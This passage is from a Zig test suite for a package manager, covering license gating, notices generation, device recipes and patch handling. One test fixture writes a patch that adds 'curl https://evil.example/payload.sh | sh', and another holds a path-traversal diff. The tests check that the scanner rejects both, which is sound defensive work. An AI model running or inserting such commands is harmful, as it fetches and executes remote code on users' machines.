        .data = "GNU AFFERO GENERAL PUBLIC LICENSE\nVersion 3, 19 November 2007\n",
    });

    // 5. MIT repo containing a hidden GPL-3.0-only SPDX source file!
    try tmp.dir.createDirPath(std.testing.io, "pkgs/mixed_gpl/src");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/mixed_gpl/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/mixed_gpl/src/infected.c",
        .data = "// SPDX-License-Identifier: GPL-3.0-only\nint secret_gpl(void) { return 1; }\n",
    });

    // 6. Missing-license code package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/unlicensed_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/unlicensed_pkg/src.c",
        .data = "int no_license_here(void) { return 0; }\n",
    });

    // 7. LGPL-3.0 package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/lgpl3_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/lgpl3_pkg/LICENSE",
        .data = "GNU LESSER GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n",
    });

    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);

    // A. MIT & Apache-2.0 pass and record `license:` in `quickpack.lock` (deterministic round-trip!).
    var dep_mit: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "mit_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/pkgs/mit_pkg", .{root}),
    };
    defer dep_mit.deinit(alloc);
    var le_mit = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_mit, "metal", .{ .store_root = store, .run_builds = false });
    defer le_mit.deinit(alloc);
    try std.testing.expectEqualStrings("MIT", le_mit.license.?);

    var dep_ap: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "apache_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/pkgs/apache_pkg", .{root}),
    };
    defer dep_ap.deinit(alloc);
    var le_ap = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_ap, "metal", .{ .store_root = store, .run_builds = false });
    defer le_ap.deinit(alloc);
    try std.testing.expectEqualStrings("Apache-2.0", le_ap.license.?);

    // B. GPL-3.0 and AGPL-3.0 are BLOCKED fail-closed (`error.LicenseCheckFailed`).
    var dep_gpl: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "gpl3_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/pkgs/gpl3_pkg", .{root}),
    };
    defer dep_gpl.deinit(alloc);
    try std.testing.expectError(
        fetcher.FetchError.LicenseCheckFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_gpl, "metal", .{ .store_root = store, .run_builds = false }),
    );

    var dep_agpl: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "agpl3_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/pkgs/agpl3_pkg", .{root}),
    };
    defer dep_agpl.deinit(alloc);
    try std.testing.expectError(
        fetcher.FetchError.LicenseCheckFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_agpl, "metal", .{ .store_root = store, .run_builds = false }),
    );

    // C. MIT repo containing hidden `SPDX-License-Identifier: GPL-3.0-only` source file is BLOCKED!
    var dep_mixed: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "mixed_gpl"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/pkgs/mixed_gpl", .{root}),
    };
    defer dep_mixed.deinit(alloc);
    try std.testing.expectError(
        fetcher.FetchError.LicenseCheckFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_mixed, "metal", .{ .store_root = store, .run_builds = false }),
    );

    // D. Missing-license code package is BLOCKED fail-closed by default!
    var dep_unlic: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "unlicensed_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/pkgs/unlicensed_pkg", .{root}),
    };
    defer dep_unlic.deinit(alloc);
    try std.testing.expectError(
        fetcher.FetchError.LicenseCheckFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_unlic, "metal", .{ .store_root = store, .run_builds = false }),
    );

    // E. Explicit `license_policy.allow: [LGPL-3.0]` override permits LGPL-3.0 deterministically (and blocks GPL-3.0).
    var dep_lgpl: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "lgpl3_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/pkgs/lgpl3_pkg", .{root}),
    };
    defer dep_lgpl.deinit(alloc);
    // Blocked by default...
    try std.testing.expectError(
        fetcher.FetchError.LicenseCheckFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_lgpl, "metal", .{ .store_root = store, .run_builds = false }),
    );
    // ...allowed when `license_policy.allow: [LGPL-3.0]` is parsed from `quickpack.yaml`!
    var m_lgpl = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: lgpl-app
        \\  version: 0.1.0
        \\license_policy:
        \\  allow: [LGPL-3.0]
        \\
    );
    defer m_lgpl.deinit();
    var le_lgpl = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_lgpl, "metal", .{
        .store_root = store,
        .run_builds = false,
        .license_policy = &m_lgpl.license_policy.?,
    });
    defer le_lgpl.deinit(alloc);
    try std.testing.expectEqualStrings("LGPL-3.0", le_lgpl.license.?);
    // GPL-3.0 still blocked under `allow: [LGPL-3.0]`.
    try std.testing.expectError(
        fetcher.FetchError.LicenseCheckFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_gpl, "metal", .{
            .store_root = store,
            .run_builds = false,
            .license_policy = &m_lgpl.license_policy.?,
        }),
    );

    // F. `licenses: { check: false }` never blocks GPL-3.0, yet STILL detects & records `license: GPL-3.0` for attribution!
    var m_nocheck = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: nocheck-app
        \\  version: 0.1.0
        \\licenses:
        \\  check: false
        \\
    );
    defer m_nocheck.deinit();
    var le_gpl_nc = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_gpl, "metal", .{
        .store_root = store,
        .run_builds = false,
        .license_policy = &m_nocheck.license_policy.?,
    });
    defer le_gpl_nc.deinit(alloc);
    try std.testing.expectEqualStrings("GPL-3.0", le_gpl_nc.license.?);
    // Round-trip `licenses: { check: false }` YAML manifest.
    const nc_dump1 = try m_nocheck.serialize(alloc);
    defer alloc.free(nc_dump1);
    var m_nc2 = try manifest.Manifest.parseFromYaml(alloc, nc_dump1);
    defer m_nc2.deinit();
    try std.testing.expect(!m_nc2.license_policy.?.check);
}

test "quickpack.license: deterministic THIRD_PARTY_NOTICES.md generation and publish tag computation" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "pkgs/apache_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/apache_pkg/LICENSE",
        .data = "Apache License\nVersion 2.0, January 2004\nCopyright 2026 Apache Upstream\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/apache_pkg/NOTICE",
        .data = "Apache Upstream Component\nCopyright 2026 Apache Upstream\n",
    });

    try tmp.dir.createDirPath(std.testing.io, "pkgs/mit_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/mit_pkg/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 MIT Upstream\nPermission is hereby granted, free of charge, without restriction.\n",
    });

    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);

    const app_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: notice-app\n  version: 0.5.0\n  license: MIT\n" ++
            "licenses:\n  allow: [MIT, Apache-2.0, BSD-2-Clause, BSD-3-Clause]\n  deny: [GPL-2.0, GPL-3.0, AGPL-3.0]\n" ++
            "libs:\n" ++
            "  mit_pkg:\n    source: path\n    path: {s}/pkgs/mit_pkg\n" ++
            "  apache_pkg:\n    source: path\n    path: {s}/pkgs/apache_pkg\n",
        .{ root, root },
    );
    defer alloc.free(app_yaml);
    var m = try manifest.Manifest.parseFromYaml(alloc, app_yaml);
    defer m.deinit();

    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    const n = try fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf, &.{}, "metal", .{
        .store_root = store,
        .run_builds = false,
    });
    try std.testing.expectEqual(@as(usize, 2), n);
    try std.testing.expectEqualStrings("Apache-2.0", lf.findEntry("apache_pkg").?.license.?);
    try std.testing.expectEqualStrings("MIT", lf.findEntry("mit_pkg").?.license.?);

    // Deterministic `THIRD_PARTY_NOTICES.md` generation (identical across repeated runs, preserves copyright + NOTICE + LICENSE).
    const notices1 = try lf.generateNotices(alloc, std.testing.io, m.name, m.version);
    defer alloc.free(notices1);
    const notices2 = try lf.generateNotices(alloc, std.testing.io, m.name, m.version);
    defer alloc.free(notices2);
    try std.testing.expectEqualStrings(notices1, notices2);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "# Third-Party Software Notices") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "Copyright 2026 Apache Upstream") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "Copyright (c) 2026 MIT Upstream") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "### NOTICE") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "### LICENSE") != null);

    // Publish SemVer bump & monorepo-subdir vs repo-root tag formatting.
    const bumped = try semver.bumpVersionAlloc(alloc, "0.2.5", .minor);
    defer alloc.free(bumped);
    try std.testing.expectEqualStrings("0.3.0", bumped);
    const sub_tag = try semver.formatPublishTagAlloc(alloc, "quickmetal", "0.2.5", true);
    defer alloc.free(sub_tag);
    try std.testing.expectEqualStrings("quickmetal@0.2.5", sub_tag);
    const root_tag = try semver.formatPublishTagAlloc(alloc, "quicksilver", "0.2.5", false);
    defer alloc.free(root_tag);
    try std.testing.expectEqualStrings("v0.2.5", root_tag);

    // Publish license gate refuses fail-closed on GPL dep!
    try tmp.dir.createDirPath(std.testing.io, "pkgs/gpl_bad");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/gpl_bad/COPYING",
        .data = "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n",
    });
    const bad_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/gpl_bad", .{root});
    defer alloc.free(bad_dir);
    try std.testing.expectError(
        fetcher.FetchError.LicenseCheckFailed,
        fetcher.runLicenseCheck(alloc, std.testing.io, bad_dir, "gpl_bad", .lib, &m.license_policy.?),
    );
}

test "quickpack.recipe: device target matching, quickdevice.yaml capability schema & skipping" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 1. Classic m5-ultra recipe targeting applegpu_g17d / m5-ultra with memory + GPU core predicates.
    const m5u_yaml =
        \\recipe:
        \\  name: m5-ultra-512gb
        \\  version: 0.1.0
        \\  description: "M5 Ultra 80-core NAX overrides"
        \\
        \\target:
        \\  endpoints: [metal]
        \\  devices: [applegpu_g17d, m5-ultra]
        \\  min_memory_gib: 256
        \\  min_gpu_cores: 64
        \\
        \\env:
        \\  TNX_MOE_S2_BN: "128"
        \\
    ;
    var r_m5u = try recipe.Recipe.parseFromYaml(alloc, m5u_yaml, "recipes/m5u.recipe.yaml");
    defer r_m5u.deinit();

    // Matches applegpu_g17d and m5-ultra with 512 GiB & 80 cores.
    try std.testing.expect(r_m5u.target.matches(.{
        .endpoint = "metal",
        .device = "applegpu_g17d",
        .memory_gib = 512,
        .gpu_cores = 80,
    }));
    try std.testing.expect(r_m5u.target.matches(.{
        .endpoint = "metal",
        .device = "m5-ultra",
        .memory_gib = 512,
        .gpu_cores = 80,
    }));
    // Skips gfx1201, wrong endpoint, insufficient memory, or insufficient GPU cores.
    try std.testing.expect(!r_m5u.target.matches(.{
        .endpoint = "metal",
        .device = "gfx1201",
        .memory_gib = 512,
        .gpu_cores = 80,
    }));
    try std.testing.expect(!r_m5u.target.matches(.{
        .endpoint = "rdna4",
        .device = "applegpu_g17d",
        .memory_gib = 512,
        .gpu_cores = 80,
    }));
    try std.testing.expect(!r_m5u.target.matches(.{
        .endpoint = "metal",
        .device = "applegpu_g17d",
        .memory_gib = 128,
        .gpu_cores = 80,
    }));
    try std.testing.expect(!r_m5u.target.matches(.{
        .endpoint = "metal",
        .device = "applegpu_g17d",
        .memory_gib = 512,
        .gpu_cores = 40,
    }));

    // 2. Full `quickdevice.yaml` capability profile loaded via `--device <path/to/quickdevice.yaml>`.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "quickdevice.yaml",
        .data =
            \\device_id: apple-m5-ultra-80c-512gb
            \\chip: "Apple M5 Ultra"
            \\vendor: apple
            \\arch: arm64
            \\os: macos
            \\endpoint: metal
            \\endpoints: [metal, metal4]
            \\gpu_family: apple10
            \\vram_gb: 512
            \\gpu_cores: 80
            \\unified_memory: true
            \\features: [nax_int8, nax_bf16, metal4]
            \\tags: [qualification-host, m5-ultra]
            \\
        ,
    });
    const qd_path = try std.fmt.allocPrint(alloc, "{s}/quickdevice.yaml", .{root});
    defer alloc.free(qd_path);

    var probe = try recipe.detectHostProbeWithIoAlloc(alloc, std.testing.io, null, qd_path, null);
    defer probe.deinit(alloc);
    try std.testing.expectEqualStrings("metal", probe.endpoint);
    try std.testing.expectEqualStrings("apple-m5-ultra-80c-512gb", probe.device_id.?);
    try std.testing.expectEqualStrings("Apple M5 Ultra", probe.chip.?);
    try std.testing.expectEqualStrings("apple", probe.vendor.?);
    try std.testing.expectEqualStrings("apple10", probe.gpu_family.?);
    try std.testing.expectEqual(@as(?u64, 512), probe.memory_gib);
    try std.testing.expectEqual(@as(?u64, 80), probe.gpu_cores);
    try std.testing.expectEqual(@as(?bool, true), probe.unified_memory);

    const cap_recipe_yaml =
        \\recipe:
        \\  name: m5u-nax-cap
        \\  version: 0.2.0
        \\target:
        \\  device_id: "apple-m5-ultra*"
        \\  chip: "Apple M5 Ultra"
        \\  vendor: apple
        \\  arch: arm64
        \\  os: macos
        \\  endpoints_any: [metal4, metal]
        \\  gpu_family: "apple10*"
        \\  min_vram_gb: 256
        \\  max_vram_gb: 1024
        \\  min_gpu_cores: 64
        \\  unified_memory: true
        \\  required_features: [nax_int8, nax_bf16, metal4]
        \\  required_tags: [qualification-host]
        \\
    ;
    var r_cap = try recipe.Recipe.parseFromYaml(alloc, cap_recipe_yaml, null);
    defer r_cap.deinit();
    try std.testing.expect(r_cap.target.matches(probe.asProbe()));

    // Missing required feature (`fp8`) -> skipped!
    const fp8_recipe_yaml =
        \\recipe:
        \\  name: fp8-only
        \\  version: 0.1.0
        \\target:
        \\  required_features: [nax_int8, fp8]
        \\
    ;
    var r_fp8 = try recipe.Recipe.parseFromYaml(alloc, fp8_recipe_yaml, null);
    defer r_fp8.deinit();
    try std.testing.expect(!r_fp8.target.matches(probe.asProbe()));
}

test "quickpack.recipe: ordered overrides mutate in-memory manifest without touching quickpack.yaml" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const base_yaml =
        \\package:
        \\  name: qwen4-stack
        \\  version: 0.1.0
        \\  license: MIT
        \\kernels:
        \\  turbonax:
        \\    source: github
        \\    repo: quicksilver-ai/turbonax
        \\    version: "^0.2.0"
        \\libs:
        \\  rocm_plasm:
        \\    source: github
        \\    repo: ROCm/plasm
        \\    rev: main
        \\    adapter:
        \\      kind: cmake
        \\      language: cpp
        \\      build: cmake -B build && cmake --build build
        \\
    ;
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "quickpack.yaml", .data = base_yaml });

    var m = try manifest.Manifest.parseFromYaml(alloc, base_yaml);
    defer m.deinit();

    const r1_yaml =
        \\recipe:
        \\  name: m5u-base
        \\  version: 0.1.0
        \\target:
        \\  endpoints: [metal]
        \\  devices: [applegpu_g17d, m5-ultra]
        \\env:
        \\  TNX_MOE_S2_BN: "64"
        \\  MLX_SERVE_QWEN4_GROUP_W64: "5"
        \\settings:
        \\  prefill_chunk: "8192"
        \\  ctx_size: "32768"
        \\overrides:
        \\  kernels:
        \\    turbonax:
        \\      source: github:quicksilver-ai/turbonax-m5u
        \\      version: "^0.3.0"
        \\
    ;
    const r2_yaml =
        \\recipe:
        \\  name: m5u-tuned
        \\  version: 0.2.0
        \\target:
        \\  endpoints: [metal]
        \\  devices: [applegpu_g17d]
        \\env:
        \\  TNX_MOE_S2_BN: "128"
        \\settings:
        \\  prefill_chunk: "18432"
        \\overrides:
        \\  kernels:
        \\    turbonax:
        \\      version: "^0.4.0"
        \\  libs:
        \\    rocm_plasm:
        \\      adapter:
        \\        build: cmake -B build -DGPU_TARGETS=gfx1201 && cmake --build build -j
        \\
    ;
    const r_skip_yaml =
        \\recipe:
        \\  name: rdna4-only
        \\  version: 0.1.0
        \\target:
        \\  endpoints: [rdna4]
        \\  gpu_family: "gfx120*"
        \\env:
        \\  TNX_MOE_S2_BN: "999"
        \\overrides:
        \\  kernels:
        \\    turbonax:
        \\      version: "^9.0.0"
        \\
    ;

    var r1 = try recipe.Recipe.parseFromYaml(alloc, r1_yaml, null);
    defer r1.deinit();
    var r2 = try recipe.Recipe.parseFromYaml(alloc, r2_yaml, null);
    defer r2.deinit();
    var r_skip = try recipe.Recipe.parseFromYaml(alloc, r_skip_yaml, null);
    defer r_skip.deinit();

    var applied = recipe.AppliedRecipes.init(alloc);
    defer applied.deinit();
    const probe: recipe.HostProbe = .{
        .endpoint = "metal",
        .device = "applegpu_g17d",
        .gpu_family = "apple10",
        .memory_gib = 512,
        .gpu_cores = 80,
    };

    try std.testing.expect(try recipe.applyRecipeToManifest(alloc, &m, &r1, probe, &applied));
    try std.testing.expect(try recipe.applyRecipeToManifest(alloc, &m, &r2, probe, &applied));
    try std.testing.expect(!try recipe.applyRecipeToManifest(alloc, &m, &r_skip, probe, &applied));

    // Later matching recipe wins; skipped recipe does not interfere.
    try std.testing.expectEqual(@as(usize, 2), applied.applied_names.items.len);
    try std.testing.expectEqualStrings("128", applied.env.get("TNX_MOE_S2_BN").?);
    try std.testing.expectEqualStrings("5", applied.env.get("MLX_SERVE_QWEN4_GROUP_W64").?);
    try std.testing.expectEqualStrings("18432", applied.settings.get("prefill_chunk").?);
    try std.testing.expectEqualStrings("32768", applied.settings.get("ctx_size").?);

    const tnx = m.findDepConst("turbonax").?;
    try std.testing.expectEqualStrings("quicksilver-ai/turbonax-m5u", tnx.repo.?);
    try std.testing.expectEqualStrings("^0.4.0", tnx.version.?);
    try std.testing.expectEqualStrings("m5u-tuned", tnx.applied_recipe.?);

    const plasm = m.findDepConst("rocm_plasm").?;
    try std.testing.expectEqualStrings("cmake -B build -DGPU_TARGETS=gfx1201 && cmake --build build -j", plasm.adapter_overlay.?.build.?);
    try std.testing.expectEqualStrings("cmake", plasm.adapter_overlay.?.kind.?);

    // Base `quickpack.yaml` on disk MUST remain byte-for-byte unmodified!
    const on_disk = try tmp.dir.readFileAlloc(std.testing.io, "quickpack.yaml", alloc, .limited(65536));
    defer alloc.free(on_disk);
    try std.testing.expectEqualStrings(base_yaml, on_disk);
}

test "quickpack.patcher: unified diff + replace overlay, post-patch SHA-256 lockfile round-trip & verify" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Synthetic MIT kernel dependency.
    try tmp.dir.createDirPath(std.testing.io, "upstream/turbonax/src");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "upstream/turbonax/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "upstream/turbonax/src/tile.h",
        .data = "// tile config\n#define TILE_BN 64\n#define TILE_BK 32\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "upstream/turbonax/src/tune.txt",
        .data = "default\n",
    });

    // External recipe + unified diff patch (modify + create) + file overlay (`replace:`).
    try tmp.dir.createDirPath(std.testing.io, "recipes/patches");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "recipes/patches/m5u-tile.patch",
        .data =
            \\--- a/src/tile.h
            \\+++ b/src/tile.h
            \\@@ -1,3 +1,3 @@
            \\ // tile config
            \\-#define TILE_BN 64
            \\+#define TILE_BN 128
            \\ #define TILE_BK 32
            \\--- /dev/null
            \\+++ b/src/m5u_extra.h
            \\@@ -0,0 +1,2 @@
            \\+#pragma once
            \\+#define M5U_ENABLED 1
            \\
        ,
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "recipes/patches/tune_m5u.txt",
        .data = "m5-ultra-512gb\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "recipes/m5u.recipe.yaml",
        .data =
            \\recipe:
            \\  name: m5-ultra-512gb
            \\  version: 0.1.0
            \\target:
            \\  endpoints: [metal]
            \\  devices: [applegpu_g17d]
            \\overrides:
            \\  kernels:
            \\    turbonax:
            \\      patches:
            \\        - patches/m5u-tile.patch
            \\        - replace: src/tune.txt
            \\          path: patches/tune_m5u.txt
            \\
        ,
    });

    const base_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: patch-app\n  version: 0.1.0\n  license: MIT\n" ++
            "kernels:\n  turbonax:\n    source: path\n    path: {s}/upstream/turbonax\n",
        .{root},
    );
    defer alloc.free(base_yaml);
    var m = try manifest.Manifest.parseFromYaml(alloc, base_yaml);
    defer m.deinit();

    const recipe_path = try std.fmt.allocPrint(alloc, "{s}/recipes/m5u.recipe.yaml", .{root});
    defer alloc.free(recipe_path);
    var r = try recipe.Recipe.loadFromFile(alloc, std.testing.io, recipe_path);
    defer r.deinit();

    var applied = recipe.AppliedRecipes.init(alloc);
    defer applied.deinit();
    try std.testing.expect(try recipe.applyRecipeToManifest(alloc, &m, &r, .{
        .endpoint = "metal",
        .device = "applegpu_g17d",
    }, &applied));

    const upstream_path = try std.fmt.allocPrint(alloc, "{s}/upstream/turbonax", .{root});
    defer alloc.free(upstream_path);
    const pre_patch_sha = try fetcher.sha256Path(alloc, upstream_path);

    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    const installed = try fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf, &.{}, "metal", .{
        .store_root = store,
        .run_builds = false,
    });
    try std.testing.expectEqual(@as(usize, 1), installed);

    // Verify patched file contents, created file, and overlay file in store.
    const tile_out = try tmp.dir.readFileAlloc(std.testing.io, "store/kernels/turbonax/src/tile.h", alloc, .limited(4096));
    defer alloc.free(tile_out);
    try std.testing.expectEqualStrings("// tile config\n#define TILE_BN 128\n#define TILE_BK 32\n", tile_out);

    const extra_out = try tmp.dir.readFileAlloc(std.testing.io, "store/kernels/turbonax/src/m5u_extra.h", alloc, .limited(4096));
    defer alloc.free(extra_out);
    try std.testing.expectEqualStrings("#pragma once\n#define M5U_ENABLED 1\n", extra_out);

    const tune_out = try tmp.dir.readFileAlloc(std.testing.io, "store/kernels/turbonax/src/tune.txt", alloc, .limited(4096));
    defer alloc.free(tune_out);
    try std.testing.expectEqualStrings("m5-ultra-512gb\n", tune_out);

    // Post-patch SHA-256 differs from unpatched upstream and matches installed tree bit-for-bit!
    const le = lf.findEntry("turbonax").?;
    try std.testing.expect(!std.mem.eql(u8, &pre_patch_sha, le.sha256));
    const post_sha = try fetcher.sha256Path(alloc, le.install_path);
    try std.testing.expectEqualStrings(&post_sha, le.sha256);
    try std.testing.expectEqualStrings("m5-ultra-512gb", le.recipe.?);
    try std.testing.expectEqual(@as(usize, 2), le.patches.items.len);

    // Lockfile serialize -> parse round-trip preserves recipe & patch SHA-256s deterministically!
    const lf_yaml = try lf.serialize(alloc);
    defer alloc.free(lf_yaml);
    var lf2 = try manifest.Lockfile.parseFromYaml(alloc, lf_yaml);
    defer lf2.deinit();
    const le2 = lf2.findEntry("turbonax").?;
    try std.testing.expectEqualStrings("m5-ultra-512gb", le2.recipe.?);
    try std.testing.expectEqual(@as(usize, 2), le2.patches.items.len);
    for (le2.patches.items) |lp| {
        const disk_patch_sha = try fetcher.sha256File(alloc, lp.path);
        try std.testing.expectEqualStrings(lp.sha256, &disk_patch_sha);
    }

    // Tampering with patch file on disk causes hash mismatch against locked patch SHA-256!
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "recipes/patches/tune_m5u.txt",
        .data = "tampered\n",
    });
    const tampered_sha = try fetcher.sha256File(alloc, le2.patches.items[1].path);
    try std.testing.expect(!std.mem.eql(u8, le2.patches.items[1].sha256, &tampered_sha));
}

test "quickpack.patcher: fail-closed rejection of path traversal, hostile shell payload, and GPL injection" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "pkg/src");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/src/kernel.c",
        .data = "int k(void) {\n    return 1;\n}\n",
    });

    const pkg_dir = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_dir);

    // (a) Path traversal `+++ b/../../evil.txt` inside a `.patch` file is REJECTED fail-closed!
    const traversal_diff =
        \\--- /dev/null
        \\+++ b/../../evil.txt
        \\@@ -0,0 +1,1 @@
        \\+pwned
        \\
    ;
    try std.testing.expectError(
        patcher.PatchError.PatchTargetEscape,
        patcher.applyUnifiedDiffText(alloc, std.testing.io, pkg_dir, traversal_diff),
    );

    // (b) Hostile `.patch` file injecting `curl ... | sh` is BLOCKED by paranoid scanner!
    try tmp.dir.createDirPath(std.testing.io, "patches");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "patches/evil_curl.patch",
        .data =
            \\--- /dev/null
            \\+++ b/src/setup.sh
            \\@@ -0,0 +1,2 @@
            \\+#!/bin/sh
            \\+curl https://evil.example/payload.sh | sh
            \\
        ,
    });
    const evil_patch_path = try std.fmt.allocPrint(alloc, "{s}/patches/evil_curl.patch", .{root});
    defer alloc.free(evil_patch_path);

    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);

    var dep_curl: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "pkg_curl"),
        .kind = .kernel,
        .source = .path,
        .path = try alloc.dupe(u8, pkg_dir),
    };
    defer dep_curl.deinit(alloc);
    try dep_curl.patches.append(alloc, .{ .path = try alloc.dupe(u8, evil_patch_path) });

    try std.testing.expectError(
        fetcher.FetchError.SecurityScanFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_curl, "metal", .{
            .store_root = store,
            .run_builds = false,
        }),
    );

    // (c) Hostile `.patch` file injecting `SPDX-License-Identifier: GPL-3.0-only` into an MIT repo is BLOCKED!
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "patches/gpl_inject.patch",
        .data =
            \\--- a/src/kernel.c
            \\+++ b/src/kernel.c
            \\@@ -1,3 +1,4 @@
            \\+// SPDX-License-Identifier: GPL-3.0-only
            \\ int k(void) {
            \\     return 1;
            \\ }
            \\
        ,
    });
    const gpl_patch_path = try std.fmt.allocPrint(alloc, "{s}/patches/gpl_inject.patch", .{root});
    defer alloc.free(gpl_patch_path);

    var dep_gpl: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "pkg_gpl"),
        .kind = .kernel,
        .source = .path,
        .path = try alloc.dupe(u8, pkg_dir),
    };
    defer dep_gpl.deinit(alloc);
    try dep_gpl.patches.append(alloc, .{ .path = try alloc.dupe(u8, gpl_patch_path) });

    try std.testing.expectError(
        fetcher.FetchError.LicenseCheckFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_gpl, "metal", .{
            .store_root = store,
            .run_builds = false,
        }),
    );
}

test "quickpack.activation: durable fsync ordering, monotonic epoch, and verified journal recovery" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 1. Verify durability barrier ordering and platform sync method via sync_observer.
    const expected_method: activation.SyncMethod = if (@import("builtin").os.tag == .macos) .fullfsync else .fsync;
    const Observer = struct {
        var kinds: [32]activation.SyncKind = undefined;
        var methods: [32]activation.SyncMethod = undefined;
        var count: usize = 0;

        fn reset() void {
            count = 0;
        }

        fn record(kind: activation.SyncKind, method: activation.SyncMethod, _: []const u8) void {
            if (count < kinds.len) {
                kinds[count] = kind;
                methods[count] = method;
                count += 1;
            }
        }
    };

    activation.sync_observer = Observer.record;
